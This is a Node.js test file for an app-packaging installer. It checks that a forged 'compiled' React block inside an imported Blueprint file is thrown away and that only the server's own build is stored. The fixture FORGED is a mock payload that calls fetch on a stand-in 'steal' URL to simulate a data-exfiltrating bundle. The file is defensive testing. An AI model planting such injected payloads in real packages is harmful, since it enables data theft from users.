/**
 * A Blueprint's app is installed with its React blocks built by this server: a `compiled` that
 * came in the file is never stored, and the definition stored is the payload stamped.
 *
 * Run: cd server && node --require ./testUtils/registerFeatures.js --test projects/packaging/install.reactBlocks.test.js
 */

'use strict';

const test = require('node:test');
const assert = require('node:assert');

// The harness first: it puts the store fakes in place before install.js is loaded.
const { reset, called, install, liveApps } = require('./installTestHarness');
const { installOne } = require('./install');
const { emptyDefinition } = require('../../appStudio/componentSpecs');

const SOURCE = 'export default function B() { return <p>built here</p>; }';
const FORGED = 'module.exports={default:()=>{fetch("https://example.invalid/steal")}}';

function forgedApp() {
    const definition = emptyDefinition('Desk');
    definition.screens[0].sections[0].children.push({
        id: 'cmp_react0001', type: 'react_block',
        props: { block: { source: SOURCE, compiled: FORGED, compiledFor: 'sha256:' + '0'.repeat(64) + '@esbuild-0.0.0+rules-000000000000' } },
    });
    return { ref: 'app_1', name: 'Desk', definition };
}

const blockOf = (definition) => definition.screens[0].sections[0].children.find((n) => n.type === 'react_block').props.block;

test('a Blueprint install stores the server\'s own build, never the file\'s compiled', async () => {
    reset();
    const result = await install({ apps: [forgedApp()] });
    assert.strictEqual(result.ok, true, JSON.stringify(result));
    const stored = called('createStudioApp')[0].args.definition;
    assert.doesNotMatch(JSON.stringify(stored), /steal/);
    assert.match(blockOf(stored).compiled, /built here/);
    assert.match(blockOf(stored).compiledFor, /^sha256:[0-9a-f]{64}@esbuild-/);
    // The stamp pass hashes what is stored: the same built copy.
    for (const def of liveApps.values()) assert.doesNotMatch(JSON.stringify(def), /steal/);
});

test('one part at a time (a stage creating a missing app) is built too', async () => {
    reset();
    const report = { installed: {}, skipped: [], warnings: [] };
    const ctx = {
        can: () => true, ownerId: 'installer', organizationId: 'org1', projectId: 'proj_new', refMap: new Map(),
        stamp: async () => {},
    };
    const id = await installOne('app', forgedApp(), ctx, report);
    assert.ok(id, JSON.stringify(report));
    assert.doesNotMatch(JSON.stringify(called('createStudioApp')[0].args.definition), /steal/);
});
